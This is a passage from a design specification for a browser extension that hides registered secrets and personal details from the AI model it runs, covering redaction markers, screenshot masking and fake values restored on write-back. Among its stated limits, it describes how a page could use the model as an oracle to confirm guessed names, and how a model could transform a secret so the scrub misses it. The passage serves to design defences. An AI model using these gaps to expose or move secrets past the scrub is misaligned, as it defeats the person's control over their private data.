  other, and text edited around a value leaves it exempt while an edited value is scrubbed. A key that cannot be read,
  or one minted again after the browser cleared session storage, matches no token: the send exempts nothing, and the
  chip shows again on the next scan. The exemption is accepted only from the person's own surfaces (the HUD's and
  sidebar's composer, an extension page's call, this browser's chat page), never from a page or a hub device; from
  them the field is ignored and the turn is scrubbed. No token is stored: a run's stored turn is what the model read,
  and a resume does not scrub it again (`inputScrubbed`), and a chat sends the turns it stored from `scrubbedFrom` on
  as they are, so a later crossing of the turn leaves the value sent as is and scrubs nothing it did not already
  scrub. The value sent as is is in the stored turn and in both exports, because it is what the model read, and the
  turn's display names it (`asIs`), so a reader sees it was sent on purpose. Every other crossing still scrubs the
  value: a tool result that echoes it is redacted as before.
- **Per call**: an option, `scrubInput: false`, on the calls that start or extend a run (`ml.agent`, `ml.step`,
  `createAgent`, `say`). Built so far in the worker only: `START_RUN`, `RESUME_RUN` and `INJECT_MESSAGE` take it,
  honoured for an extension page's call. `ml.agent`, `ml.step`, `createAgent` and `say` get it in ruling 39's PR 3,
  where it has an effect from a page.
- **One setting**, `scrubPersonInput`, on by default, in the DevTools Settings panel. It is the person's: never
  written by `change_setting`, `ml.settings` or a page. The upgrade row: a stored config from before the key reads
  as on.

**The extension's own key, with no registration.** The by-value detector also matches the key the extension itself
holds, the saved `apiKey` (OpenWebUI's bearer key, `chrome.storage.sync`) and the replaced keys the worker remembers
(`retired` in `sw-scrub.ts`, up to 8), as the config holds it: a value, in the forms `secretsOf` gives, and only from
12 characters (`MIN_KEY`). A match is `[REDACTED:window-ml-api-key]`, a lowercase slug so it never meets a registry
name. #1948 does not do this: its `secretsOf` scrub (`apiKey`, the chat and price URLs, the model filter) runs at the
crossings into a model or script, and the person's input is not one of them. The extension holds no other model key:
a cloud provider's key is a connection in OpenWebUI (`docs/CLOUD-MODELS.md`), out of the extension's reach, and the
shape list is what catches it in a person's turn. The URLs and the model filter are not matched in the person's
input: they are not credentials, and the person names them in ordinary questions. Row: with an empty registry, a turn
holding the saved key, and one holding a key replaced since the worker started, each reach the model as
`[REDACTED:window-ml-api-key]`; an 11-character key is not matched.

The most specific level wins. A page may pass the option for its own string and never changes the setting.
Recommended: a page's `scrubInput: false` turns off the SHAPE detector only. A registered value is the person's own
declaration, and a page is not the person, so a page-started string is always scrubbed by value, as #1948 already
does; Shane's line that a default-held value must never reach the model without the person's override is the reason.

**The open points: ruled since, or recommended.**

- **A detected value is offered to the store (ruling 41)**, in a way the person can ignore at no cost. The offer is on
  the chip, while the draft still holds the value: "Remember as a secret" opens the store's add row with the kind as
  the name and `mask` as the type, and nothing is added without the person's save. With no store set up, the chip
  offers the same "Remember as a secret", and it opens the store's setup (ruling 33's form) first, then the add row
  with the value. Ignoring it costs nothing: no dialog, no extra click to send, and the offer goes when the draft is
  sent. Row, with a store and with none: a draft with a detected value sends on the first click with nothing added to
  the store and no store set up, and after the send no offer remains in the composer or the transcript; with none,
  taking the offer opens setup before the add row. Never as an inbox item: an item would have to hold the value until
  acted on, which is storing it unregistered. Never from a remote host (ruling 33 defers remote entry) and never from
  a page-started string.
- **No store set up (ruling 42).** By value has nothing to match and the shape detector runs anyway, since it needs
  no store. The person gets ruling 33's inbox item, which recommends setting the store up or dismissing it. A
  detection while no store is set up does not raise the item again once it is dismissed: the dismissal is durable,
  and Settings stays the way in. Row: a shape detection with an empty registry and a dismissed item adds no inbox
  item.
- **A store that cannot be READ (ruling 44)** is not an empty one: the turn is held in the composer with the reason
  and a retry, and "send as is" for the whole turn is the person's override. A detection never blocks a send; this
  is the one hold, and it fails closed as #1948 fails every other crossing. A caller with no composer (`ml.agent` from
  the console, a script's `say`, a steer from the inbox) is rejected with an error that says the secret store could
  not be read and names `scrubInput: false`, which only an extension-page caller can use to send anyway: from a page
  the option is shape-only, so a page-started call is rejected until the store can be read. A remote host (the web
  build, the phone) gets the same rejection from the runtime and shows it with a retry. In the first build a remote
  person has no per-value override; the only override is the runtime's `scrubPersonInput` setting, changed on the
  computer.
- **Shared with the host's `looks_secret`, or separate?** Recommended: separate. `looks_secret`
  (`src/facts.rs` in window-ml-host) classifies a PATH by its components (`.env`, `id_*`, `*.pem`, `.ssh/`); the
  shape list classifies TEXT. One list would hold two kinds of rule. The shape list is shared within the extension
  instead: one module that this detector and scrub PR 2's patterns over tool output both read, so a person's turn
  and a tool result are judged by the same shapes. An attachment whose file name `looks_secret` would match is a
  candidate for a stronger default later, from a copy of the host's list with a parity row, not from this list.

**Rows the build lands with.**

- A registered value typed, pasted, in an attachment's text, in a page selection and in a later `say()` comes out
  redacted in what the model read and in the stored session, and the value is in neither.
- Each shape matches its fixture and does not match its prefix in prose, a commit hash, a UUID or plain base64.
- "Send as is" sends that span only; a second value in the same turn is still redacted, and a resumed history keeps
  the exempt span and scrubs the rest.
- "Send as is" exempts the span whose content matches the turn's digest; a draft edited after the scan so that the
  digest no longer matches gets the span redacted. A page-started call that passes an exemption gets the value
  redacted (e3's row).
- `scrubInput: false` from the person's call sends the turn as is; from a page it leaves the registered value
  redacted (e3's row).
- An attachment holding a registered value is redacted in the value store's text and left as attached under
  `/files`; "send as is" on its chip keeps the value in the stored text.
- The upgrade: a fixture session written by the old code, with a registered value in a person's turn, is resumed,
  and the model's history holds the placeholder while the stored session is unchanged.
- No page, content script or model tool can send the scan message, change `scrubPersonInput` or learn a name (e3's
  rows), and a janitor reads the build.

### A session row leaves the worker scrubbed (RULED 2026-11-19: Shane, ruling 61, in the coordinator's session)

**The rule.** A session row (`SessionSummary`) is scrubbed by registered value wherever it leaves the worker:

- the session server's index updates and the snapshot a page gets when it attaches;
- the sinks, the hub's among them, which seal and publish it to every paired device;
- the hub runtime's list;
- `sessions.list` and `sessions.search`, live and archived rows and a search's snippet;
- the HUD's bring-here list, a held run's page URL included;
- the Settings storage report's titles.

Every string in the row but its identifiers (`id`, `kind`, `status`, `model`, `startedBy.id` and `.kind`, `lineage`'s
ids; `ROW_IDENTIFIERS` in [`session-row-scrub.ts`](../../src/session/session-row-scrub.ts)) is text and is scrubbed:
the task, the title, the page's URL and title, a device's name, and a field a later build adds, without naming it. A
match is `[REDACTED:<NAME>]`, as in the person's own turn. The index keeps its rows as they are and each exit scrubs, so
a value registered after a row was sent is sent again scrubbed (`onRegistryChanged`), and a row an older build stored
leaves scrubbed. A live search matches the text a client is sent, so a query holding a value finds nothing and confirms
no guess. By registered value only: a token-shaped string that is not registered is the shape detector's (ruling 39,
"Two detectors").

**Fails closed.** The scrub is synchronous, since the index is sent from synchronous code. Before the registry's first
read, a row's text is withheld: a client reads the field as absent, and a page whose URL is withheld is dropped whole.
The row is sent again once the read succeeds.

**What the person sees.** A task they typed with a registered value in it shows on every device, the chat page in
the extension included, as their words with `[REDACTED:<NAME>]` in place of the value, and so does a title made from
it. Ruling 39's transcript shows the same placeholder. A value the person sent on purpose ("send as is",
`scrubInput: false`, `scrubPersonInput` off) is scrubbed from the row too: the exemption covers the model and the
store, and the row is one of the "other crossings" that still scrub it. Shane ruled it so (ruling 61); the other
reading, honouring the turn's exemption in the row, was declined. The row scrub reads no digest of the turn's, so
honouring it later is an addition. Its cost: on a phone, a session's transcript shows a sent-as-is value while its
list row shows the marker.

**Known limits.** A turn sent with `scrubPersonInput` off or `scrubInput: false`, or stored before ruling 39's by-value
scrub, holds a registered value the person typed, so the transcript shows it while the row shows the marker; a session
stored before the scrub is not rewritten, and only its user turns on the way to the model on a resume are scrubbed. An
archived session's search runs over its stored text in the archive, so a query holding a value can match it; the row and
snippet that come back are scrubbed. A link built from a scrubbed URL opens the URL with the marker in it. A row's keys
are scrubbed as its text is (two that scrub to one text are numbered); before the registry's first read, a key is kept
only when it has a schema's shape (letters only, lowercase first, at most 32), so a registered value of that shape used
as a key survives that path.

### Personal details: a third kind of registered value (ruling 93)

**The ruling** (Shane, 2026-11-20, in the coordinator's session). The registry gets a kind for a personal detail: a full
name, an address, a phone number. The model never sees one. It can fill one into a form by name, and the value is
blanked in text and in screenshots. Nothing here is built. The kind is `detail`, beside ruling 32's `mask` and `use`.

**Stored as a value.** A `detail` entry keeps its value in `ml_secret_registry`, as a `use` entry does, for two reasons:
a handle needs the value to fill a field, and the screenshot mask needs it to find rendered text. Hash-only storage
would buy nothing here. A name or an address is in a dictionary, and ruling 32 states that a weak value is not protected
from offline guessing by whoever holds the profile. What protects a `detail` is the store's place (local, never synced,
backed up or exported, "The scrub as built") and not its form. The bounds are the registry's: one of the 64 entries, at
most 512 characters, a name matching `[A-Z0-9_]{1,40}`. The minimum length differs (below).

**The looser match.** A detail is written by people and pages in many ways, so the exact match misses most of them. The
rule, applied to the registered value and to the text alike:

1. Unicode NFKC, then `toLowerCase()` with no locale, which folds case (`ANN LEE` and `Ann Lee` match).
2. Each run of whitespace (any character `\s` matches, the no-break space, a newline and a tab included) becomes one
   space, and the registered value is trimmed. An address split over two lines matches the same address on one.
3. A match is bounded: the character before it and the one after it are neither a letter nor a digit (`\p{L}`,
   `\p{N}`), so `Ann Lee` does not match inside `Joann Leeds`.
4. The text keeps a map from each normalised unit back to the original, so the replacement covers the original span,
   its own case and whitespace included.

**Not folded**, each a limit stated to the person: diacritics (`Zoë` and `Zoe` are two values), punctuation and
abbreviation (`St.` and `Street`), a hyphen for a space, and order (`Lee, Ann`). In a script written without spaces
(Chinese, Japanese, Thai) a name inside a sentence has a letter on both sides, so step 3's bound never lets it match:
a gap, not lifted in the first build, since dropping the bound for those scripts would match a short name inside
unrelated words. An entry may carry up to 4 variants
under one name (proposed), each matched as the value is. A variant counts toward the registry's forms, not its entries.

**A phone number** (proposed, beyond the ruling's minimum). A value made of digits and the separators `+`, space, `.`,
`-`, `(` and `)` also matches any run of the same digits in the same order with any of those separators between them,
bounded by non-digits. `+32 470 12 34 56` then matches `+32470123456` and `+32 (470) 12.34.56`. A national form
(`0470 12 34 56` for the same number) is a variant, never derived, since which prefix replaces a country code differs by
country. The rule applies only when the value holds at least 7 digits.

**The forms.** The looser match applies to the value as written and JSON-escaped, where the escapes `\n`, `\r`, `\t`
and the no-break space's escape (a backslash, then `u00a0`) count as whitespace. A percent-encoded form matches with a
space as `%20` or `+` and the hex digits in either case. The base64 and shell-escaped forms are matched exactly as
written, since case folding breaks base64; a detail inside base64 is caught only in the case it was registered in.

**The minimum length, and what a false hit costs** (proposed). A `detail` is at least 6 characters after normalisation,
not 8. `Ann Lee` is 7, and a detail is meant to match ordinary text, so the floor's reason for a `mask` entry (a short
value occurs by chance) does not apply in the same way. What a false hit costs:

- The model reads `[REDACTED:FULL_NAME]` where the text held someone else with that name, or a street that shares a
  name with one in the person's address. The output is corrupted for that span only.
- A task that needs the model to read the detail fails: "check the delivery address on this order" shows the model only
  the marker. That is what the kind is for. The person's own turn can carry the value with ruling 39's "send as is";
  a page's text has no such flag.
- A one-word value (no whitespace and no digit: a surname alone, a city) blanks every occurrence on every page. The
  form allows it, says so in one line, and suggests the full form.

The hit rate on real pages is measured in the build PR, on captured page text with synthetic common names and
addresses, as ruling 39's patterns are measured on real output; the floor of 6 stays provisional until then (the
coordinator's call).

**Where it is matched.** Every crossing "The scrub as built" lists, with two exceptions, and each covers only text the
page itself supplied. A page-started model request (`FETCH_LLM` and the stream port) and an error answered to a page
(`forPage`) skip `detail` entries. The page composed every message of its own request and holds the text of its own
error, so scrubbing a detail there hides nothing from the page. Text the worker adds to a run a page started (a fetch
made with the person's cookies, a tool result from another tab, in a run the worker hosts) is the worker's, not the
page's, and is scrubbed of details as of any entry. A detail the worker hands a page inside an answer's `data` is
outside the scrub already ("Known limits" of "The scrub as built"), so the skip adds no route of its own. Scrubbing it
would also give an approved page a cheap way to confirm a guess: it sends a candidate name, and the model it drives
repeats the marker. For a high-entropy `mask` value that oracle is the known limit already stated; a name or an address
is cheap to guess, so for those it becomes a real leak. The turn the person sends is scrubbed of details as of any entry
(ruling 39).

**Use by handle.** A `detail` is filled by name with the handle mechanism ("Shape" above): the run is granted entries
by name, and the model holds a handle with no data in it. What differs from a `use` secret:

- **The sink is a page field, not a background fetch.** `type` takes a handle for the whole value of a field
  (`{ handle: "HOME_ADDRESS" }`). The worker writes the value; the model's arguments, the step's display and both
  exports show `[detail: HOME_ADDRESS]`.
- **The scope is an origin**: the origin of the frame that owns the field, not the top page's. The first fill of an
  entry on that origin in a run asks, and the card names the entry and the origin. A field in a cross-origin frame
  asks for that frame's origin, and the card shows both the frame's origin and the top page's. A policy can allow it
  after that (`docs/spec/POLICIES.md`). A `use` secret's path, method and header scope do not apply.
- **No `echoes` refusal.** A page that shows the detail back (an order's confirmation) is the normal case. The scrub
  blanks it on the way to the model, so nothing is refused.
- **Ruling 30's exemption does not apply.** That exemption covers a password-class field holding what the run typed.
  A detail is scrubbed by value wherever it is read, whoever wrote it, so the field the run filled reads back as the
  marker.
- **Parts.** An address form has separate fields (street, city, postcode). Each part is its own entry
  (`HOME_STREET`, `HOME_CITY`, `HOME_POSTCODE`); the registry has no structured detail. A part under 6 characters (a
  4-digit postcode) can be filled by handle but is not scrubbed.
- **Not in the first build:** a handle inside longer text (a letter signed with `FULL_NAME`). It would make every typed
  text a sink, and it stays open.

**Masked in screenshots, `look` and `locate`.** Ruling 30's channel mask blanks a held FIELD. A detail is any rendered
text, so the mask finds it in the page first. For each capture:

1. **Find.** The content script, in its isolated world, walks the text nodes of the document, its same-origin frames and
   its open shadow roots. It groups them by their nearest block-level ancestor (a computed `display` that is not an
   inline one) and joins each group's text in DOM order. It runs the looser match over each joined text and turns each
   match into a `Range`, which may span several text nodes. It takes the range's `getClientRects()`. An `input`'s or a
   `textarea`'s value is matched alone, and its rectangle is the element's box.
2. **Capture**, through the path the tool uses today.
3. **Find again**, and paint the union of both reads' rectangles opaque, padded by 2 CSS pixels and scaled by the
   capture's device pixel ratio and zoom. The painting is done on the captured bitmap, in the worker or the offscreen
   document, before the model, the store or an export sees it. Nothing is painted in the page, which could observe or
   undo it. Two reads that disagree still give the union, and the run log records a `secrets`/`mask-moved` mechanic.
4. The painted image is the one the run keeps, so the sidebar and both exports show what the model saw. The raw capture
   is never stored.

**A capture that reaches the page.** One does: `CAPTURE_TAB` (`page-relay.ts`, `background.ts`) answers an approved
page with a capture of its own tab, so it can crop to an element, and a page-hosted run's tool can return a capture to
the page. The rule is keyed on who receives the bitmap and on the origin of the document captured, never on which tab
it was or who started the run:

- a capture whose bitmap reaches a page, of a document of the SAME origin as that page: not painted for `detail`
  entries. The page's origin can draw and read that document's text already, so painting hides nothing, and a painted
  rectangle would be the oracle the text skip removes (the page draws candidate names and reads which were painted). A
  second tab of the same origin falls here too;
- a capture whose bitmap reaches a page, of a document of ANOTHER origin: painted;
- a capture that never reaches a page (a run the worker hosts, a model backend, the store, an export): painted.

The origin compared is the captured tab's top document's. A same-origin page holding a cross-origin frame gets the
frame's text painted, since the page cannot read that frame.

A full-page capture taken in tiles gets the two reads for each tile. `locate`'s text answer and the accessibility tree a
CDP read returns are text crossings, scrubbed with the looser match. A closed shadow root and a cross-origin frame are
read only through CDP's piercing DOM read, when CDP is attached; otherwise their text is not masked. The walk's bound
(proposed): 4 MiB of text. Past it, the capture is refused with one line naming the reason, never sent unmasked.

**Gaps**, stated plainly:

- **Text that is not text in the DOM**: an image, a canvas, a video frame, a PDF rendered by the viewer, and CSS
  generated content (`::before`, `::after`). There is no OCR, so none of these is masked.
- **Text split across blocks**: a match spans inline elements (`<b>Ann</b> Lee`) but never two blocks (two table cells,
  two `div`s). Text that CSS reorders (`order`, `direction`, absolute positioning) is matched in DOM order, not in the
  order it is drawn. `text-transform` changes only case, which the match folds.
- **It filters; it detects nothing.** Only registered details are blanked. A name the person did not register, a first
  name alone when the full name is registered, and a detail that was transformed (initials, reversed, encoded) all
  reach the model.
- **Text drawn only between the two reads** (an animation, a marquee, a value that blinks in): neither read sees it,
  and the capture does.
- **A site that controls a second origin.** An approved site that also controls the other origin (its own second
  domain, in a frame or in another tab) can draw candidate names there and read the painted rectangles from the
  capture it receives. Painting stays the rule; this residual is stated, not closed.
- **Layout leaks a little.** A painted rectangle has the width of the text it covers.

**A session secret: a second registration origin** (rulings 96, the question card, and 97, the session secret: Shane,
2026-11-20, in the coordinator's session, numbered in the plan by #2077; [`SHELL_INTERACTIVE.md`](SHELL_INTERACTIVE.md),
"A masked answer"). An entry has an origin as well as a kind. `settings`
is the person in Settings, kept in `ml_secret_registry`. `session` is the harness at run time: the answer to a masked
card (a `getpass()` in a cell). A `session` entry is kind `mask`. It is kept with ruling 30's page values in
`chrome.storage.session`, never on disk, and is removed when its session is deleted or archived, and in any case when
the browser closes. It shares ruling 30's bound of 256 values a session and the same fail-closed rule at the bound. The
answers to #2066's open items:

- **The name.** A generated one, `ASKED_SECRET_<n>`, numbered within the session. The card offers an optional name
  field, checked against `[A-Z0-9_]{1,40}`. The prompt's text is never the name: the program wrote it.
- **"Save to the store"** is offered on the card as a box that starts unticked: "Also keep in the store as <name>",
  with ruling 32's kinds to choose from and `mask` first. Ticking it is a registration by the person, whose entry then
  has origin `settings`. It is offered only where values are entered (ruling 33: the renderer the extension hosts).
- **Where a masked card is answered.** In the first build, only in the renderer the extension hosts, for the same reason
  ruling 33 gives. A remote host (the web build, the phone) shows the card and says the answer is typed on the computer.
  A value crossing devices gets its own ruling. This narrows #2066's flow, which lets any host answer.
- **`ml.sh`'s stdin answered by the person** registers under the same origin when the person answers in the card's
  masked box. The host cannot tell a password prompt, so the card offers the masked box as a toggle.
- **Under 8 characters**, a `session` answer is not registered (the floor), and the card says so in one line.
- **What is not promised** is #2066's: the cell holds the plaintext.

**`send` and scripted answers by name** (#2066, open for this spec). `send <id> secret:<NAME>` and a scripted rule that
names an entry are allowed only for an entry that keeps its value (`use` or `detail`); a `mask` entry has none. A `use`
entry goes only to a masked prompt, and a `detail` goes to any prompt. Each use asks the person: the card names the
entry, the call and the prompt's text. A policy for one entry and one program may allow it later. The residual is the
same as for `getpass`: the cell that receives the value holds it in plaintext, and the model's next cell can read the
variable. A handle that reaches code the model wrote is a channel the handles slice has to close. Until then, this is
the case where "never read" is weakest, and the card says so. A STORED secret's handle on `ml.sh` stdin (slice 1) stays
open.

**The other specs.** The agent's notes and `lib/` (FILE_ATTACHMENTS.md, both ideas of 2026-11-22) hold what the model
wrote, which it wrote from what it saw, already scrubbed. A detail the model never saw cannot be in them, so they add
no path. Reading them back crosses the `/files` read scrub, which applies `detail` entries with the rest.

**Rows e3 will need**, by name:

- `detail-case-and-space`: `ANN`, a newline and `lee` match `Ann Lee`; `Joann Leeds` does not match `Ann Lee`.
- `detail-replaces-original-span`: the replacement covers the original text, its case and whitespace included.
- `detail-phone-separators`: each separator form of one number matches; a run of the same digits inside a longer
  digit run does not.
- `detail-variant`: a variant is matched under its entry's name; a fifth variant is refused.
- `detail-floor`: a 5-character detail is refused at registration; a one-word detail is accepted with the warning.
- `detail-not-on-page-request`: a page-started request holding a registered name reaches the backend unchanged, and an
  error to the page holding it is not marked (no oracle).
- `detail-worker-text-in-page-run`: in a run a page started, a tool result the worker built from another tab and a
  fetch made with the person's cookies are scrubbed of a registered name.
- `detail-capture-to-page`: a page's `CAPTURE_TAB` of its own tab, and a capture of a second tab of the same origin
  returned to it, come back with no `detail` painted; a capture of another origin's tab returned to the page, a
  cross-origin frame inside a same-origin capture, and every capture that reaches no page are painted.
- `detail-handle-fill`: `type` with a handle fills the field; the arguments, display and exports show
  `[detail: <NAME>]`; reading the field back gives the marker.
- `detail-handle-origin-asks`: the first fill on an origin asks; a field in a cross-origin frame asks for the frame's
  origin and the card shows both origins; a page cannot start a fill.
- `detail-screenshot-painted`: a page with the name in one text node, in `<b>Ann</b> Lee` and in an input is captured
  with all three rectangles painted. The stored image is the painted one.
- `detail-screenshot-moved`: a page that moves the text between the two reads gets the union painted and a
  `mask-moved` record.
- `detail-screenshot-bound`: a page past the walk's bound gets the capture refused, never sent unmasked.
- `detail-gaps-stated`: the name in an image, in a canvas, in `::before` content, split across two cells, inside a
  Japanese sentence with no spaces, and drawn only between the two reads is NOT masked; a page that controls a second
  origin drawn in a frame reads which candidates were painted (the stated residual). These rows pin the stated gaps,
  so a change to them is seen.
- `session-secret-registered-before-resume`: a `getpass` answer is scrubbed from the cell's next output, and is gone
  with the session.
- `session-secret-remote-refused`: a masked card answered from a remote host is refused.
- `send-by-name`: `secret:<NAME>` on a `mask` entry is refused; on a `use` entry to a plain prompt it is refused; on a
  masked prompt it asks.

### The inbox item names three kinds (ruling 94)

**The ruling** (Shane, 2026-11-20). Ruling 33's inbox item says what the store is for, in the three kinds. The text,
for whoever builds the item. Each line is one sentence or two that a person reads at a glance:

- **Use, never read**: a password or an API key. The model puts it where it belongs, by name, and never sees it.
- **Never read**: a token the model could come across where it works, in a file, a command's output or a process list.
  It is blanked wherever it turns up, and the model cannot use it.
- **Blank before the model sees it**: your full name, your address, a phone number. Blanked in text and in screenshots
  of pages, and filled into a form by name when you allow it.

One line below them gives the limits: "Not caught: a value changed before it is shown (cut, reversed, or encoded in an unusual way),
text inside an image, and a value shorter than 8 characters (6 for a personal detail)."

The three lines replace the form's two-type text in ruling 33 ("The form"), and the form's type choice lists the three
in this order with "Never read" (`mask`) preselected. The kinds' names in the code (`use`, `mask`, `detail`) are not
shown to the person.

### A redacted value written back to its own file is restored (rulings 100 and 101)

**The rulings** (Shane, 2026-11-22, in the coordinator's session). 100: a `[REDACTED:<NAME>]` marker in a write to a
path P expands back to the real value only if P currently holds that value, checked at write time with nothing stored
between calls. A marker written anywhere else stays literal. No gate and no ask. 101: the `*` mask of the file reader
(`RangedReader.read`, so Python's `/files` mount and `ml.fs`) becomes a per-secret FAKE VALUE of the same length,
derived from a keyed hash over the secret's NAME and never over its value, tagged as a placeholder; a write to P that
contains a fake is spliced like a marker, and a fake written anywhere else stays a fake. The coordinator's calls under
the two rulings (D1 to D10, 2026-11-29) are written in below.

**What is built, and what is not.** BUILT: the read, where every reader of an attachment's bytes shows the session's
fakes (`RangedReader.read`, so Python's `/files` mount, and code's `ml.dereference` of an attached file, `derefWhole`,
which reads under the run's session), and the offscreen document as holder, which is every write into `/files/agent/`
today: Python's mount at a file's close, and a rename. NOT BUILT: `ml.fs`'s write members (they are EROFS until slice
3, and get the splice unchanged when they land, since they commit through the same reader), and the host as holder (it
waits on the change that wires the mount's whole-file read and write, `fetchWhole`/`storeWhole`, which have no caller
yet). A program's own write is not mediated and never will be (Shane, 2026-11-29, rejecting a refusal of a shell write
that carries a marker): what it writes is what lands, and the model is told to edit a file in place or write it through
`ml.fs`.

**The defect they rule out.** A model reads a file that holds a secret, edits another line and writes the file back.
What it read was the marker or the mask, so what it writes destroys the secret in the file. After the rulings the
round trip leaves the secret's bytes as they were, and the model has still never read them.

**Why this opens nothing.** The restored bytes come out of P and go into P, in one write. The value reaches no path
that did not hold it, and every read of P is scrubbed after the write as before. What the model gains is the power to
MOVE a value inside its own file. That is the residual: a file that a program runs or reads can be rewritten so the
program prints the value changed (reversed, split), which the scrub does not match. A model with an approved write to
that file could already write a program that reads the file and does the same, so the residual is the scrub's existing
one ("a value changed before it is shown"), with no new reader.

**The forms, in a stable order (D3).** A session's forms are listed in an order a newcomer never moves an older name
in: the config's fields in a fixed order (the server, the prices, the API key, the model filter: slugs
`window-ml-server`, `window-ml-prices`, `window-ml-api-key`, `window-ml-model-filter`), each field's forms from the
current config first and then from each replaced one (`secretFieldsOf`, `secretFieldsNow`); then the registry's entries
in their stored order (an add appends), each with its value's forms in `valueForms` order. A form already listed is not
listed again, and a form's index counts every form of its name, so a duplicate dropped moves no other fake
(`namedForms`, `src/secret-fake.ts`). A config field changed mid-session gets new fakes for its new forms, and the
replaced value's forms move to later indices, so their fakes change too: a fake of the replaced value read before the
change is dead and lands as written (ruling 101's rule for a dead fake). The current value's fake does not depend on
what the worker remembers, so it survives an eviction. Other fields' fakes do not move.

**An occurrence (D5).** The rule is local, so a read of any range agrees with a read of the whole file once the range
is widened by twice the longest form less one byte on each side. Over P's RAW BYTES, every match of every form is
found; then (a) a match wholly inside a longer one is dropped, and of two matches on the SAME span the one of the form
earlier in the order is kept; (b) a remaining match that partly overlaps another remaining match is not an occurrence;
(c) every other remaining match is an occurrence. So nested forms (a URL, its `host:port`, its host) give one
occurrence, the longest. The GitHub token pattern of `secret-mask.ts` has no name and is never an occurrence. A form
shorter than 8 bytes has no fake.

**The fake (ruling 101).**

- *Shape.* For a form of `L` bytes (UTF-8), the fake is `L` ASCII bytes: the tag `RDCT`, then `L - 4` characters of
  `[A-Za-z0-9]`. The registry's shortest value is 8 characters (`REGISTRY_MIN_VALUE`), so a fake has at least 4
  derived characters. The alphabet makes a fake inert inside any quoted context (JSON, a shell word, a `.env` line, a
  URL).
- *Derivation.* HMAC-SHA256 under the session's fake key over (the name, the form's index among that name's forms,
  `L`, a counter starting at 0, a block index), each byte below 248 taken modulo 62 and the rest skipped, so the
  characters are uniform. The value is not an input, its length aside: a fake says which occurrences are the same
  secret and nothing else. A config secret uses its field's slug as the name (D4).
- *Distinct by construction.* At `L` = 8 the derived part has about 23.8 bits, so the birthday bound is not relied on:
  the worker derives a session's fakes in the stable order, and a fake equal to, inside or around an earlier fake or
  any form, letters in any case, is derived again with the counter raised.
- *The key.* The session's key is HMAC-SHA256 of the session's hash under one master key of 32 random bytes the worker
  makes once and keeps in `chrome.storage.local` (`ml_fake_key`, declared `secrets.fake-key` with audience `never`, a
  backup entry `never`). The master key never reaches a turn, an export, a backup, the run log, an error's text or
  anything the model reads; it does not sync. Without it (a new profile, a restore, the extension's storage cleared) a
  session's older fakes are dead: one written to a file stays as written. That is stated to nobody, since nothing can
  tell a dead fake from text. A session's forms with their fakes are a worker cache, dropped on any change of the
  registry or a secret setting.
- *What the reader shows.* An occurrence's bytes are replaced by its form's fake; a read that cuts through an
  occurrence gets the matching slice of the fake, so two reads of one range agree and a file's size and offsets stay
  true, as under the mask. Every other match (a partial overlap, a GitHub token, a form under 8 bytes) is `*` at the
  same length, as today. A case-insensitive form has one fake, whatever case the file holds.
- *Who knows what (D9).* The worker answers `FILES_SECRET_FORMS` for one named session with each form's `find`, `ci`,
  `put`, `name`, `index`, `fake` and `marker`, for the offscreen document only, as before; a message naming no session
  gets nothing. The model is not told the name on this path: a tool result that carries a fake carries no marker for
  it, since the fake is not the value.
- *What the model is told.* What `RDCT…` is, and that writing it back to the file it was read from keeps the secret, is
  to be in the API docs' Secrets section: NOT BUILT, the small-fixes lane's later PR, with the restore's scope: Python's
  mount at a file's close and a rename onto the file; not `ml.fs` until its writes land, not an `ml.sh` program, not a
  host file.

**The splice.** A MEDIATED write is one whose bytes the extension hands to the holder of P as P's new content.

- *What is spliced.* In the new content, each fake of the session, and each `[REDACTED:<NAME>]` marker of a name whose
  marker restores, is a SLOT. Only the `[REDACTED:<NAME>]` shape restores (D4): registry names and
  `[REDACTED:window-ml-api-key]`; `[server]`, `[price service]` and `[model filter]` stay literal. The k-th slot of a
  fake, counted from the start of the content, takes the bytes of the k-th occurrence of that fake's form in the
  current P. The k-th marker of a name takes the bytes of the k-th occurrence of any of that name's forms, by offset.
  So the file's own spelling (an escaped or encoded form) is restored exactly. A fake keeps the content's length; a
  marker changes it.
- *No occurrence.* A slot whose form, or name, has no occurrence in the current P stays literal: P does not hold the
  value, which is ruling 100's condition. A P that does not exist holds nothing.
- *More slots than occurrences (D10).* NOT RULED, open with Shane. Built as the coordinator's default, one branch in
  the code: a slot past the last occurrence takes the FIRST occurrence's bytes, since the file already holds the value.
  The other reading (the ledger's holder, flaky-ci) refuses the write.
- *The offscreen document as holder (D1).* The splice is made at the commit, over each whole written file. IndexedDB
  ends a transaction that awaits anything but its own requests, so P's bytes cannot be read inside the store's commit:
  the reader reads P's stored bytes and version BEFORE the transaction, splices outside it, and puts the result with
  `ifVersion`, which the store checks inside the transaction. P changed in between (another channel's commit) is read
  and spliced once more; a second change fails the commit with EAGAIN and P is as it was. A Python `close()` then
  raises `BlockingIOError` (EAGAIN), and the file is not written. A write that carries no slot reads nothing of P.
- *A rename onto P (D6).* Python's mount commits each file at its own close, so the atomic-save pattern (write `tmp`,
  `os.replace(tmp, P)`) would splice against `tmp`, which holds nothing, and then replace P with the fake. So a rename
  of a file onto a P whose bytes it can restore is a mediated write: the source's content is spliced against P, stored
  as P (with `ifVersion`), and the source is unlinked, in one commit. A rename that restores nothing moves the node.
- *What a slot reads (D7).* P as stored before the transaction. A transaction that renames onto P and then writes P
  splices against P's bytes from before it. Python's transactions hold one file each, so this binds only once `ml.fs`
  writes land.
- *The host as holder.* NOT BUILT (see above); the wire shape is agreed with the host lane (2026-11-29). No registered
  value crosses from the worker to the host. The worker reads P with `fetchWhole` at a basis that carries `sha256` (the
  hash of the bytes it read), finds the occurrences, and writes with `storeWhole` with that basis: the content with its
  slots left in, and on the commit `commit { id, splice: { parts } }`, one part per restored slot, `{ at, drop, from,
  take }` ("the `drop` bytes at `at` of the sent content are replaced by the `take` bytes at `from` of the current P"),
  in raw-byte offsets, sorted by `at` and not overlapping. The host reads P once into memory through the held parent (no
  symlink followed), checks the basis and its hash over that buffer, splices from the same buffer and renames the result
  over P; a change answers `ChangedSinceJudged`, and the worker reads again and retries once, then refuses. A P with
  another name (a hard link, `st_nlink` > 1) is refused as `HardLinked` at `store` or at the commit, with no retry,
  since reading P again cannot change its link count; the file is unchanged. The host declares `hello.splice = { max }`
  (1 MiB; null over the hub, where there are no mounts). A malformed `splice` (unsorted or overlapping parts, a part out
  of range of the sent content or of P, more than 4096 parts, a `splice` on a put's commit or on a store of a new file)
  answers `BadRequest`, writes nothing and drops the store, since it is the client's defect and not a race to retry. A P
  over `max` (its basis carries no hash) and a landed file over the store's cap answer `EFBIG` with `size` and `cap`. A
